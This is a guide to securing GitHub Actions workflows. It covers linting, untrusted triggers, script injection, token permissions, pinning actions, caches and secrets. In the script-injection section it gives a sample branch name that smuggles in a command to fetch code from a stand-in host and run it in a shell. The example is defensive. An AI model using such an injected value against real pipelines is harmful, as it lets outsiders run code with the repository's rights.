# Security of workflows

Read this when you write or review a workflow that has a secret, a token that can write, a release, or code from people outside the team.
A workflow is a program that runs with the rights of the repository, on input that others can choose.

This page gives the questions and the order.
The details change several times a year, so they stay with their owners: GitHub's [secure use reference](https://docs.github.com/en/actions/reference/security/secure-use), and the audits of [zizmor](https://docs.zizmor.sh/audits/).

## Contents

- [Run the linter first](#run-the-linter-first)
- [The one question: who chose the code, and what can the job reach](#the-one-question-who-chose-the-code-and-what-can-the-job-reach)
- [Code from outside](#code-from-outside)
- [Text from outside in a script](#text-from-outside-in-a-script)
- [Permissions](#permissions)
- [Actions from others](#actions-from-others)
- [Caches](#caches)
- [Secrets](#secrets)
- [What is public](#what-is-public)
- [What this page leaves out](#what-this-page-leaves-out)

## Run the linter first

```bash
zizmor .github/workflows/
```

It reads the files and changes nothing; with `--offline` it also sends nothing.
It finds most of what this page describes: text from an event inside a script, an action that is not pinned, a token with more rights than the job needs, a risky trigger, a cache in a job that publishes.

- Read each finding with its confidence, and judge it for this repository.
  A finding is a prompt to look, not a verdict.
- A finding that is accepted gets a line that says why, where the tool can read it.
  A tool whose findings are ignored wholesale is turned off in everybody's head.
- Run it in the pipeline too, so that a new workflow is read before it is merged.

A linter does not know what the secrets are worth, who may open a pull request, or what the release reaches.
The rest of this page is for that.

## The one question: who chose the code, and what can the job reach

For each job, two answers:

| | The job can reach nothing of value | The job has a secret, a token that writes, or a cache that others read |
| --- | --- | --- |
| **The code and its input come from the team** | Fine | Fine, with the least rights |
| **Somebody outside chose the code or the input** | Fine: this is what a pull request from a fork is | **The dangerous square** |

Every known attack on a workflow is a way into the fourth square: a trigger that gives a fork's code the secrets, a title of a pull request that becomes a line of shell, an action whose tag was moved, a cache that a low-trust run filled and a release job restored.

When a job is in that square, do not harden it; take it apart.
One workflow runs the outside code with nothing to take and saves its result as an artifact.
A second one, with the rights, reads the result as data, checks its form, and never runs anything from it.

## Code from outside

A `pull_request` run from a fork has no secrets and a token that only reads.
That is the protection, and it is the reason why a job fails there.

- Do not "fix" the missing secret with the trigger `pull_request_target`.
  It runs with the rights of the base repository, and a checkout of the pull request's code there runs outside code with those rights.
  The rule is: never run the code of the pull request under it.
  Many projects use it safely for a label, a comment or a triage step that reads the pull request as data and checks nothing out; write that limit as a comment at the top of such a workflow, for the person who extends it.
  GitHub blocks that trigger by default in public repositories now, and its page on [using it securely](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target) says when it is still right.
- A job that needs a secret skips on a fork and says so ([experience.md](experience.md#for-a-contributor-from-outside)).
  What it would have proved runs after the merge, or after a maintainer has read the change and started it.
- The first run of a new contributor waits for approval.
  Approving it means: I have read what this change makes the workflow run.
  A change to a workflow file, to a script of the pipeline or to a build file is the part to read.
- A trigger on a comment, a label or the end of another workflow runs with rights too, on an event that somebody outside can cause.
  Treat it as the fourth square.
- A workflow that gives an AI agent the text of an issue or a pull request, and tools, is the same square with a new way in.
  That is a subject of its own: read the vendor's guidance for the agent, and have it audited.

## Text from outside in a script

`${{ }}` is replaced with its value before the shell reads the script.
A branch named `x";curl evil|sh;"` then is a line of your script.

```yaml
# Wrong: the title becomes part of the script
- run: echo "Title: ${{ github.event.pull_request.title }}"

# Right: the title is a value of a variable
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title: $TITLE"
```

What somebody outside can choose: titles, bodies, comments, names of branches and tags, the name and the address of an author, the names of files in a change.
The same holds for a value that is written into `GITHUB_ENV` or `GITHUB_OUTPUT` and used later.

## Permissions

- Start each workflow with no rights, and give each job what it needs:

  ```yaml
  permissions: {}
  ```

  `contents: read` at the top is as common among careful projects, and is fine for workflows whose jobs all only read.

  When a workflow names any permission, every one that it does not name is set to none, so the first line already takes the defaults away.

- What the token may do without that line depends on a setting of the repository or the organisation.
  Do not rely on it; write the line.

- A job that only builds and tests needs `contents: read`.
  The job that publishes is the only one that writes, and it does nothing else.

- `persist-credentials: false` on the checkout keeps the token out of the working folder, where a later step or an uploaded artifact could take it.

## Actions from others

An action is code from somebody else that runs with your job's rights.
A tag can be moved to other code by whoever controls that repository; in 2025 and 2026 that happened to several widely used actions, and the workflows that named a tag ran the attacker's code.

- **Pin by commit**, with the version in a comment for the reader and the updater:

  ```yaml
  - uses: actions/checkout@<full commit> # v6.0.1
  ```

- **A pin alone is not enough.**
  - The commit must belong to the repository it names and not only to a fork of it; a linter that goes online can check that.
  - An action can call other actions that are not pinned.
    GitHub's [lockfile for workflow dependencies](https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles) covers those; it does not cover a reusable workflow that a job calls.
    It is new: of 40 well-known projects read at the end of 2026, none used it yet.
  - A pin never gets a fix by itself.
    Pinning without an updater keeps the repository on the old, known fault ([upkeep.md](upkeep.md#pins)).

- **Do not take a new version on the day it appears.**
  A release that was pushed by an attacker is usually found within days; an updater with a waiting time takes it after that.

- **Know your exceptions.**
  Some tools must be named by a version tag to work at all, such as a generator of provenance whose verifier checks that tag; the line says so.
  A project's own reusable workflow called at its main branch, and a tool whose newest version the product must follow on the day, are choices that careful projects make and write down next to the line.
  A pin is the default, and the updater with its waiting time is the part that does the work: several respected projects still name tags, and the ones among them that publish from such a workflow carry the risk this section describes.

- **Fewer actions.**
  Three lines of shell that you can read are safer than an action that does the same.
  For each action ask: who maintains it, and what would it cost to do without.

- **A tool that the pipeline downloads is the same case**: a version, and a checksum that the script checks before it runs the file.

## Caches

A cache is written by one run and read by another.
When the writer is less trusted than the reader, the cache carries code upwards.

- No cache in a job that publishes or deploys.
  Build what is released from the sources, in that job.
- No secret in a cache: whoever can open a pull request can read it.
- GitHub has a key for this, `cache-mode`, and gives runs of low-trust events a cache they can only read; its page on [dependency caching](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching) has the rules.
- A setup action may turn a cache on by itself.
  Look at what the linter says about the release job.

## Secrets

- **None, where a short-lived token does it.**
  A cloud, a package registry and GitHub itself accept the identity of the workflow (OIDC, "trusted publishing") in place of a stored key.
  There is then nothing to steal and nothing to renew.
- **The smallest reach**: one secret for one purpose, on an environment that only the release job may use, with a required reviewer when a release cannot be undone.
  In the workflow, a secret is in the `env` of the one step that uses it.
  At the level of the workflow or the job, every step and every action of the job can read it.
- **Never on a command line, never printed.**
  GitHub masks a secret that it knows; it does not mask a part of it, an encoded form, or a value that a step computed.
- **A secret that was in a log is lost.**
  Renew it; deleting the log is not enough.
- **Installing an app, creating a token and changing a setting are done by the owner.**
  Say what to click, what it grants and how to undo it.

## What is public

On a public repository, everybody reads the logs, the summaries, the artifacts and the text of every pull request and issue.

- A debug option that prints the environment publishes it.
- A finding about security that is not yet fixed does not go into a log, a public issue or the text of a pull request.
  Tell the owner; the repository's way of private reporting is the place.
- An action that opens a shell on the runner for debugging hands that shell to whoever can reach it, with the job's secrets.
  Not on a job with secrets, and never on a pull request from outside.

## What this page leaves out

- Runners that you host yourself.
  On a public repository, a pull request can then run code on your machine, and a job can leave something behind for the next one.
  That needs its own design; GitHub's secure use reference has the start.
- The policies of an organisation: which actions and events are allowed.
  They are the owner's, and a workflow that a policy blocks is repaired there.
- Signing and provenance of what is released: [release.md](release.md#what-was-built-from-what).
